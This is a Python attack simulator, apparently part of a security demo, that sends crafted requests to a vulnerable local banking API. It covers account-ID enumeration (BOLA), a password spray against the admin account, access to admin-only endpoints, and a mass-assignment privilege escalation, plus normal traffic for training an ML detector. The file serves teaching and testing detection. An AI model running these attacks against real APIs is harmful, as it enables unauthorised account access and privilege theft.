"""
Attack simulator — sends crafted HTTP requests to the vulnerable API.

Each attack method simulates a realistic adversary and returns a summary dict.
X-Simulated-IP is a demo-only header that lets us fake source IPs so the
ML detector can distinguish attackers from legitimate users.
"""
import time

import requests
from rich.console import Console

BASE_URL = "http://127.0.0.1:8000"
ATTACKER_IP = "185.220.101.45"   # simulated Tor exit node

console = Console()


class AttackSimulator:
    def __init__(self, base_url: str = BASE_URL):
        self.base = base_url
        self.session = requests.Session()

    # ── helpers ──────────────────────────────────────────────────────────────

    def _login(self, email: str, password: str, ip: str = ATTACKER_IP) -> str | None:
        resp = self.session.post(
            f"{self.base}/api/auth/login",
            json={"email": email, "password": password},
            headers={"X-Simulated-IP": ip},
        )
        if resp.status_code == 200:
            return resp.json()["token"]
        return None

    def _headers(self, token: str, ip: str = ATTACKER_IP) -> dict:
        return {"Authorization": f"Bearer {token}", "X-Simulated-IP": ip}

    # ── Attack 1: BOLA ───────────────────────────────────────────────────────

    def attack_bola(self) -> dict:
        """API1 — Enumerate account IDs to access other users' balances."""
        token = self._login("alice@bank.com", "password123")
        if not token:
            return {"error": "login failed"}

        hdrs = self._headers(token)
        stolen: list[dict] = []

        for acc_id in range(1, 7):
            resp = self.session.get(f"{self.base}/api/accounts/{acc_id}", headers=hdrs)
            if resp.status_code == 200:
                data = resp.json()
                own = data["owner_id"] == 1   # Alice is user_id=1
                tag = "[green]own[/green]" if own else "[bold red]UNAUTHORIZED![/bold red]"
                console.print(
                    f"  GET /api/accounts/{acc_id} → 200  "
                    f"balance=${data['balance']:>10,.2f}  {tag}"
                )
                if not own:
                    stolen.append(data)
            else:
                console.print(f"  GET /api/accounts/{acc_id} → {resp.status_code}")
            time.sleep(0.05)

        return {"attack": "BOLA", "accounts_stolen": len(stolen)}

    # ── Attack 2: Brute Force ────────────────────────────────────────────────

    def attack_brute_force(self) -> dict:
        """API2 — Password spray against the admin account (no rate limiting)."""
        wordlist = [
            "admin", "password", "123456", "admin123", "letmein",
            "qwerty", "test", "pass", "admin_secret_99", "secret",
        ]
        target = "admin@bank.com"
        cracked = False

        for i, pwd in enumerate(wordlist, 1):
            resp = self.session.post(
                f"{self.base}/api/auth/login",
                json={"email": target, "password": pwd},
                headers={"X-Simulated-IP": ATTACKER_IP},
            )
            if resp.status_code == 200:
                tok = resp.json()["token"][:24]
                console.print(
                    f"  Attempt {i:>2}: '{pwd}' → [bold red]CRACKED!  token={tok}...[/bold red]"
                )
                cracked = True
                break
            else:
                console.print(f"  Attempt {i:>2}: '{pwd}' → 401 failed")
            time.sleep(0.02)

        return {"attack": "BruteForce", "attempts": i, "cracked": cracked}

    # ── Attack 3: BFLA ───────────────────────────────────────────────────────

    def attack_bfla(self) -> dict:
        """API5 — Regular user accesses admin-only endpoints."""
        token = self._login("alice@bank.com", "password123")
        hdrs = self._headers(token)
        hits: list[str] = []

        for ep in ["/api/admin/users", "/api/admin/transactions"]:
            resp = self.session.get(f"{self.base}{ep}", headers=hdrs)
            if resp.status_code == 200:
                console.print(
                    f"  GET {ep} → [bold red]200  Non-admin user got access![/bold red]"
                )
                hits.append(ep)
            else:
                console.print(f"  GET {ep} → {resp.status_code}")

        return {"attack": "BFLA", "endpoints_compromised": hits}

    # ── Attack 4: Mass Assignment ────────────────────────────────────────────

    def attack_mass_assignment(self) -> dict:
        """API3 — Inject privileged fields into a profile-update request."""
        token = self._login("alice@bank.com", "password123")
        hdrs = self._headers(token)

        payload = {"name": "Alice Johnson", "role": "admin"}
        console.print(f"  Sending PUT /api/users/profile  payload={payload}")

        resp = self.session.put(
            f"{self.base}/api/users/profile",
            json=payload,
            headers=hdrs,
        )
        if resp.status_code == 200:
            new_role = resp.json().get("user", {}).get("role", "?")
            console.print(
                f"  Response → [bold red]role now = '{new_role}'  "
                "PRIVILEGE ESCALATION SUCCESSFUL![/bold red]"
            )
            return {"attack": "MassAssignment", "success": True, "new_role": new_role}

        return {"attack": "MassAssignment", "success": False}

    # ── Normal traffic (for ML baseline) ────────────────────────────────────

    def simulate_normal_traffic(self):
        """Legitimate users each access only their own accounts."""
        users = [
            ("alice@bank.com",   "password123", 1, "192.168.1.10"),
            ("bob@bank.com",     "pass456",     2, "192.168.1.11"),
            ("charlie@bank.com", "qwerty",      3, "192.168.1.12"),
        ]
        own_accounts = {1: [1, 2], 2: [3, 4], 3: [5, 6]}

        for email, pwd, uid, ip in users:
            token = self._login(email, pwd, ip=ip)
            if not token:
                continue
            for acc_id in own_accounts[uid]:
                self.session.get(
                    f"{self.base}/api/accounts/{acc_id}",
                    headers=self._headers(token, ip=ip),
                )
                time.sleep(0.02)
